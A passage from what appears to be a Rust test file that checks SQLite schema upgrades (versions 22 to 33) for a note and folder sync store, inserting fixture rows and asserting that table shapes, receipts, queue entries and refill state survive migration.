        let edges = edges(item).unwrap_or_else(|| panic!("{item} has no edge record"));
        assert_eq!(
            edges.at(Some(edges.line())),
            Some(&crate::folder::shown::MovedLines::default()),
            "{item} proves no line, or something moved under it"
        );
        assert!(edges.dropped().is_empty(), "{item} dropped a line");
        (edges.line(), edges.passed(), edges.lines().len())
    };
    let floor = |item: &str| {
        let edges = edges(item).unwrap_or_else(|| panic!("{item} has no edge record"));
        assert_eq!(edges.at(Some(edges.line())), None, "{item} proves its line");
        (edges.line(), edges.passed(), edges.lines().len())
    };
    assert_eq!(proven("a"), (3, 3, 1), "the tag record's line");
    assert_eq!(proven("b"), (4, 4, 0), "a binding with no tag record");
    assert_eq!(
        floor("d"),
        (5, 5, 1),
        "two bindings may show different lines: the higher, proving nothing"
    );
    assert_eq!(
        floor("e"),
        (7, 7, 0),
        "an unreadable binding: the held version"
    );
    assert_eq!(
        edges("f"),
        None,
        "a file with no front matter shows no edge line"
    );
    assert_eq!(
        edges("copy"),
        None,
        "no buffer names a copy before it is made"
    );
    let copy = crate::folder::shown::shown(&conn, "copy").unwrap().unwrap();
    let kept = copy.original.expect("the copy keeps its original's record");
    assert_eq!(
        kept.at(Some(3)),
        None,
        "a copy made before the record proves none of its original's lines"
    );
    assert!(
        crate::folder::shown::shown(&conn, "a")
            .unwrap()
            .and_then(|shown| shown.tags)
            .is_some(),
        "the tag record is kept"
    );
    let bindings: i64 = conn
        .query_row("SELECT COUNT(*) FROM folder_files", [], |row| row.get(0))
        .unwrap();
    assert_eq!(bindings, 7, "the upgrade lost a binding");
    assert_eq!(
        floor("g"),
        (9, 9, 1),
        "an item in the bin with no binding: its edges as held, proving nothing"
    );
    let binned = crate::folder::shown::shown(&conn, "g")
        .unwrap()
        .and_then(|shown| shown.tags)
        .expect("an item in the bin keeps its tags as held");
    assert_eq!(binned.agreed().tags, vec!["k1".to_string()]);
    assert_eq!(
        binned.at(Some(9)),
        None,
        "a buffer of its file proves no tag removal at its line"
    );
    assert_eq!(
        floor("h"),
        (9, 9, 0),
        "an item with no binding and no edge still proves nothing at its line"
    );
    let fresh = open(&dir.path().join("fresh.sqlite")).unwrap();
    crate::store::put_server_item(
        &fresh,
        &crate::store::testing::note("n", "n", "n\n", "2026-01-01T00:00:00Z"),
        None,
        &marfa_rules::catalog::Catalog::empty(),
    )
    .unwrap();
    assert_eq!(
        crate::folder::shown::shown(&fresh, "n").unwrap(),
        None,
        "a store made at this schema keeps no record of an item no pull wrote"
    );
}

#[test]
fn a_merged_or_conflicted_answer_of_schema_31_proves_nothing_once_upgraded() {
    use crate::folder::bases::{Bases, Generation, Since};
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let conn = open(&path).unwrap();
    conn.execute_batch(
        "INSERT INTO queue (id, kind, payload, queued_at, idempotency_key, verdict, conflicted_copy_id)
           VALUES ('Queued.md', 'update_item', '{}', '', 'k', 'conflicted', 'copy'),
                  ('Taken.md', 'update_item', '{}', '', 'l', 'accepted', NULL);
         INSERT INTO answer_receipts (write_id, subject, id, removal, answered_at, conflicted_copy_id)
           VALUES ('Cleared.md', 'item', 'a', 0, 1, 'copy'),
                  ('Kept.md', 'item', 'a', 0, 1, NULL);",
    )
    .unwrap();
    let expected = [
        ("Merged.md", None),
        ("Queued.md", None),
        ("Cleared.md", None),
        ("Taken.md", Some("f3")),
        ("Kept.md", Some("f3")),
    ];
    for (path, _) in expected {
        let mut bases = Bases::of(Generation::written(2, Some("f2".into()), Some(1)));
        bases.add_sent(Generation::sent(path, 2, Some(1), false), None);
        assert!(bases.answer(path, 3, Some("f3".into()), Default::default()));
        bases.add_written(
            Generation::written(4, Some("f4".into()), Some(4)),
            Since::Line,
        );
        let mut bases = serde_json::to_value(&bases).unwrap();
        if path == "Merged.md" {
            bases["held"][0]["kept"] = serde_json::json!({ "body": "mine" });
        }
        for insert in [
            "INSERT INTO folder_files (path, item_id, content_hash, links, edge_lines, seen_at, bases)
               VALUES (?1, ?1, 'h', '[]', '[]', '', ?2)",
            "INSERT INTO folder_carried (item_id, home, carrier, since, content_hash, links, edge_lines, bases)
               VALUES ('carried ' || ?1, 'h', 'c', '', 'h', '[]', '[]', ?2)",
        ] {
            conn.execute(insert, [path, &bases.to_string()]).unwrap();
        }
    }
    drop(conn);
    super::super::testing::as_schema_32(&path);
    Connection::open(&path)
        .unwrap()
        .execute_batch("DROP INDEX answer_receipts_copies; PRAGMA user_version = 31;")
        .unwrap();
    let conn = open(&path).unwrap();
    for (path, print) in expected {
        for read in [
            "SELECT bases FROM folder_files WHERE item_id = ?1",
            "SELECT bases FROM folder_carried WHERE item_id = 'carried ' || ?1",
        ] {
            let bases: String = conn.query_row(read, [path], |row| row.get(0)).unwrap();
            let bases: Bases = serde_json::from_str(&bases).unwrap();
            let prints: Vec<Option<&str>> = bases
                .held
                .iter()
                .map(|generation| generation.fingerprint.as_deref())
                .collect();
            assert_eq!(prints, [print, Some("f4")], "{path}: {read}");
        }
    }
}

#[test]
fn a_delete_sent_from_a_store_of_schema_33_is_given_no_time_known_at_its_first_send() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let conn = open(&path).unwrap();
    let made = shape_of(&conn);
    drop(conn);
    crate::store::testing::as_schema_33(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[32]
        );
        conn.execute_batch(
            "INSERT INTO queue (id, kind, item_id, idempotency_key, payload, sent, queued_at)
               VALUES ('sent', 'delete_item', 'a', 'k1', '{}', 1, ''),
                      ('unsent', 'delete_item', 'a', 'k2', '{}', 0, '');",
        )
        .unwrap();
    }
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let at = "2026-11-19T10:00:00.000Z";
    let item = crate::store::testing::note("a", "a", "", at);
    upsert_item(&conn, &item, None, &Default::default()).unwrap();
    for (id, known) in [("sent", None), ("unsent", Some(at))] {
        mark_sent(&conn, id).unwrap();
        let held: Option<String> = conn
            .query_row(
                "SELECT known_at_send FROM queue WHERE id = ?1",
                [id],
                |row| row.get(0),
            )
            .unwrap();
        assert_eq!(held.as_deref(), known, "{id}");
    }
}

#[test]
fn a_store_given_schema_32_has_its_shape_and_still_owes_the_comparison_of_its_rows() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let conn = open(&path).unwrap();
    let made = shape_of(&conn);
    conn.execute_batch(
        "INSERT INTO row_receipts (write_id, item_id, name, id, batch, at, removal, answered_at, seen)
           VALUES ('owed', 'a', 'steps', 'r', 'b1', '', 0, 1, 1),
                  ('shown', 'a', 'steps', 's', 'b2', '', 0, 1, 1),
                  ('restored', 'b', 'steps', 'r', 'b3', '', 0, 1, 1);
         INSERT INTO held_tables (item_id, name, restored) VALUES ('a', 'steps', 0), ('b', 'steps', 1);",
    )
    .unwrap();
    drop(conn);
    crate::store::testing::as_schema_32(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[31]
        );
        conn.execute_batch(
            "INSERT INTO held_outcomes (item_id, name, id, op, at)
               VALUES ('a', 'steps', 'r', 'put', ''), ('b', 'steps', 'r', 'put', '');
             INSERT INTO row_receipts_past (item_id, name, id, batch, removal, answered_at, ord)
               VALUES ('a', 'steps', 'r', 'b0', 1, 1, 1), ('a', 'steps', 'r', 'b0', 0, 1, 2);",
        )
        .unwrap();
    }
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    for (kept, expected) in [
        ("seen = 0 AND passed = 1", vec!["owed"]),
        ("batch = 'b0' AND seen = 1", vec!["b0:1", "b0:2"]),
    ] {
        let writes: Vec<String> = conn
            .prepare(&format!(
                "SELECT write_id FROM row_receipts WHERE {kept} ORDER BY ord"
            ))
            .unwrap()
            .query_map([], |row| row.get(0))
            .unwrap()
            .collect::<rusqlite::Result<_>>()
            .unwrap();
        assert_eq!(writes, expected);
    }
}

#[test]
fn a_store_given_schema_29_has_its_shape_and_the_newest_once_upgraded() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let conn = open(&path).unwrap();
    let made = shape_of(&conn);
    conn.execute_batch(
        "INSERT INTO queue (id, kind, item_id, row_table, payload, queued_at, idempotency_key)
           VALUES ('undo', 'undo_rows', 'a', 'steps', '{\"batch\":\"undone\"}', '', 'k'),
                  ('write', 'write_rows', 'a', 'steps', '{\"operations\":[]}', '', 'l');
         INSERT INTO row_receipts (write_id, item_id, name, id, batch, at, removal, answered_at)
           VALUES ('undo', 'a', 'steps', 'r', 'b2', '', 0, 1),
                  ('write', 'a', 'steps', 'r', 'b1', '', 0, 1);",
    )
    .unwrap();
    drop(conn);
    crate::store::testing::as_schema_29(&path);
    assert_eq!(
        crate::folder::state::hash(shape_of(&Connection::open(&path).unwrap()).as_bytes()),
        SHAPES[28]
    );
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let undoes: Vec<Option<String>> = conn
        .prepare("SELECT undoes FROM row_receipts ORDER BY write_id")
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(undoes, [Some("undone".into()), None]);
}

#[test]
fn a_store_given_schema_28_has_its_shape_and_sets_nothing_aside_once_upgraded() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    Connection::open(&path)
        .unwrap()
        .execute_batch(
            "INSERT INTO queue (id, kind, item_id, payload, queued_at, verdict, conflicted_copy_id, idempotency_key)
               VALUES ('held', 'update_item', 'a', '{}', '', 'conflicted', 'copy', 'k');
             INSERT INTO answer_receipts (write_id, subject, id, removal, answered_at)
               VALUES ('held', 'item', 'a', 0, 1), ('cleared', 'item', 'a', 0, 1);",
        )
        .unwrap();
    crate::store::testing::as_schema_28(&path);
    assert_eq!(
        crate::folder::state::hash(shape_of(&Connection::open(&path).unwrap()).as_bytes()),
        SHAPES[27]
    );
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    for aside in ["fill_aside", "aside_rows", "aside_tables"] {
        assert_eq!(crate::store::count(&conn, aside).unwrap(), 0);
    }
    let copies: Vec<(String, Option<String>)> = conn
        .prepare("SELECT write_id, conflicted_copy_id FROM answer_receipts ORDER BY write_id")
        .unwrap()
        .query_map([], |row| Ok((row.get(0)?, row.get(1)?)))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(
        copies,
        [
            ("cleared".into(), None),
            ("held".into(), Some("copy".into()))
        ]
    );
}

#[test]
fn a_store_given_schema_27_has_its_shape_and_keeps_its_holds_marked_answered() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    crate::store::testing::as_schema_27(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[26]
        );
        conn.execute(
            "INSERT INTO folder_journal (path, item_id, missing_since, kept, reason, waits_on)
             VALUES ('Held.md', 'held', '2026-01-01T00:00:00Z', 'unsure', 'offline', '[]')",
            [],
        )
        .unwrap();
    }
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let held = crate::folder::state::journaled(&conn).unwrap();
    assert_eq!(held.len(), 1, "{held:?}");
    assert_eq!(
        held[0].kept,
        Some(crate::folder::state::Kept::Unsure(
            crate::folder::state::Unsure::on("offline", Vec::new())
        ))
    );
}

#[test]
fn a_store_given_schema_25_has_its_shape_and_keeps_a_refused_body_name_unstamped() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    crate::store::testing::as_schema_25(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[24]
        );
        conn.execute(
            "INSERT INTO body_names (item_id, kind, text, state, reason)
             VALUES ('host', 'link', 'Plan', 'refused', 'edge_constraint_violation')",
            [],
        )
        .unwrap();
    }
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let kept: (String, Option<String>, Option<i64>, Option<String>) = conn
        .query_row(
            "SELECT state, reason, refused_head, refused_instance FROM body_names
              WHERE item_id = 'host'",
            [],
            |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?, row.get(3)?)),
        )
        .unwrap();
    assert_eq!(
        kept,
        (
            "refused".into(),
            Some("edge_constraint_violation".into()),
            None,
            None
        )
    );
}

#[test]
fn a_folder_store_given_schema_24_has_its_shape_and_takes_the_made_shape() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    crate::store::testing::as_schema_24(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(version(&conn).unwrap(), 24);
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[23]
        );
    }
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
}

#[test]
fn a_copy_upgraded_from_schema_22_keeps_each_items_read_only_and_owes_a_refill() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    {
        let conn = open(&path).unwrap();
        for (id, read_only) in [("held", true), ("open", false)] {
            let mut item = wire_item(
                id,
                "core.note",
                "active",
                "2026-01-01T00:00:00.000Z",
                serde_json::json!({}),
            );
            item.read_only = read_only;
            upsert_item(&conn, &item, None, &Default::default()).unwrap();
        }
    }
    as_schema_22(&path);
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(version(&conn).unwrap(), 22);
        assert_eq!(
            crate::folder::state::hash(shape_of(&conn).as_bytes()),
            SHAPES[21]
        );
    }

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    assert_eq!(
        refill(&conn).unwrap(),
        Some(Refill {
            instance: "instance".into(),
            reach: "a".repeat(64),
            cursor: "7".into(),
            fingerprint: None,
        }),
        "a mark the server set while an older build ran would stay unread"
    );
    assert_eq!(queued(&path), [("q1".into(), "k1".into())]);
    for (id, read_only) in [("held", true), ("open", false)] {
        let item = item_by_id(&conn, id).unwrap().unwrap();
        assert_eq!((item.read_only, item.read_only_reason), (read_only, None));
    }
}

#[test]
fn a_folders_complete_copy_upgraded_from_schema_22_owes_no_refill() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    meta_set(
        &open(&path).unwrap(),
        crate::folder::settings_file::META_FOLDER,
        "folder",
    )
    .unwrap();

    as_schema_22(&path);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert!(hydrated(&conn).unwrap());
    assert_eq!(refill(&conn).unwrap(), None);
}
